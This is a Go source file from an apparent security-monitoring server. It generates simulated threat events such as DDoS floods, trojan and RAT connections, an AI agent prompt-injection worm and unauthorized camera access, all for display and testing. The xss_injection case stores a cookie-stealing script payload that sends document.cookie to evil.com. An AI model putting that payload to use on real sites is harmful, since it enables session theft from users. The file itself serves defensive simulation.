package simulation

import (
	"crypto/rand"
	"encoding/hex"
	"vigilgrid-server/internal/monitoring"
	"vigilgrid-server/internal/security"
)

type Simulator struct {
	monitor *monitoring.Monitor
	secMgr  *security.SecurityManager
}

func NewSimulator(monitor *monitoring.Monitor, secMgr *security.SecurityManager) *Simulator {
	return &Simulator{
		monitor: monitor,
		secMgr:  secMgr,
	}
}

func generateID() string {
	b := make([]byte, 8)
	rand.Read(b)
	return hex.EncodeToString(b)
}

func (s *Simulator) SimulateEvent(simulationType, clientID string) (map[string]interface{}, string) {
	switch simulationType {
	case "ddos_flood":
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "CRITICAL", clientID, "Volumetric HTTP/DDoS flood attack simulation detected.", map[string]interface{}{
			"requests_per_sec": 15000,
			"attack_vector":    "LAYER_7_GET_FLOOD",
		})
		return map[string]interface{}{
			"simulation_id": evID,
			"type":          simulationType,
			"status":        "simulated",
		}, "CRITICAL"

	case "xss_injection":
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "WARNING", clientID, "Cross-Site Scripting (XSS) injection payload detected in client request parameters.", map[string]interface{}{
			"payload_snippet": "<script>fetch('http://evil.com/steal?cookie='+document.cookie)</script>",
			"vector":          "DOM_INJECTION",
		})
		return map[string]interface{}{
			"simulation_id": evID,
			"type":          simulationType,
			"status":        "simulated",
		}, "WARNING"

	case "trojan_network":
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "WARNING", clientID, "Trojan-like suspicious outbound connection attempt detected.", map[string]interface{}{
			"destination_port": 4444,
			"protocol":         "TCP_TUNNEL",
		})
		return map[string]interface{}{
			"simulation_id": evID,
			"type":          simulationType,
			"status":        "simulated",
		}, "WARNING"

	case "rat_access":
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "CRITICAL", clientID, "RAT-like remote-access heartbeat and command polling detected.", map[string]interface{}{
			"beacon_interval_sec": 5,
			"command_channel":     "hidden_websocket",
		})
		return map[string]interface{}{
			"simulation_id": evID,
			"type":          simulationType,
			"status":        "simulated",
		}, "CRITICAL"

	case "ai_worm":
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "CRITICAL", clientID, "AI Agent Worm propagation and self-replicating prompt injection detected across peer nodes.", map[string]interface{}{
			"propagation_velocity": "high",
			"infected_nodes":       12,
			"payload_type":         "recursive_llm_instruction",
		})
		return map[string]interface{}{
			"simulation_id":        evID,
			"type":                 simulationType,
			"status":               "simulated",
			"infected_node_count":  12,
		}, "CRITICAL"

	case "unauthorized_camera":
		reqID := generateID()
		s.secMgr.RecordCameraAccess(reqID, clientID, false, "Unauthorized background camera capture attempt blocked.", true)
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "CRITICAL", clientID, "Unauthorized camera access attempt without explicit user consent.", map[string]interface{}{
			"request_id": reqID,
		})
		return map[string]interface{}{
			"simulation_id": evID,
			"request_id":    reqID,
			"type":          simulationType,
			"status":        "simulated",
		}, "CRITICAL"

	default:
		evID := generateID()
		s.monitor.RecordEvent(evID, "SIMULATED_THREAT", "INFO", clientID, "Generic security simulation event.", nil)
		return map[string]interface{}{
			"simulation_id": evID,
			"type":          simulationType,
			"status":        "simulated",
		}, "INFO"
	}
}
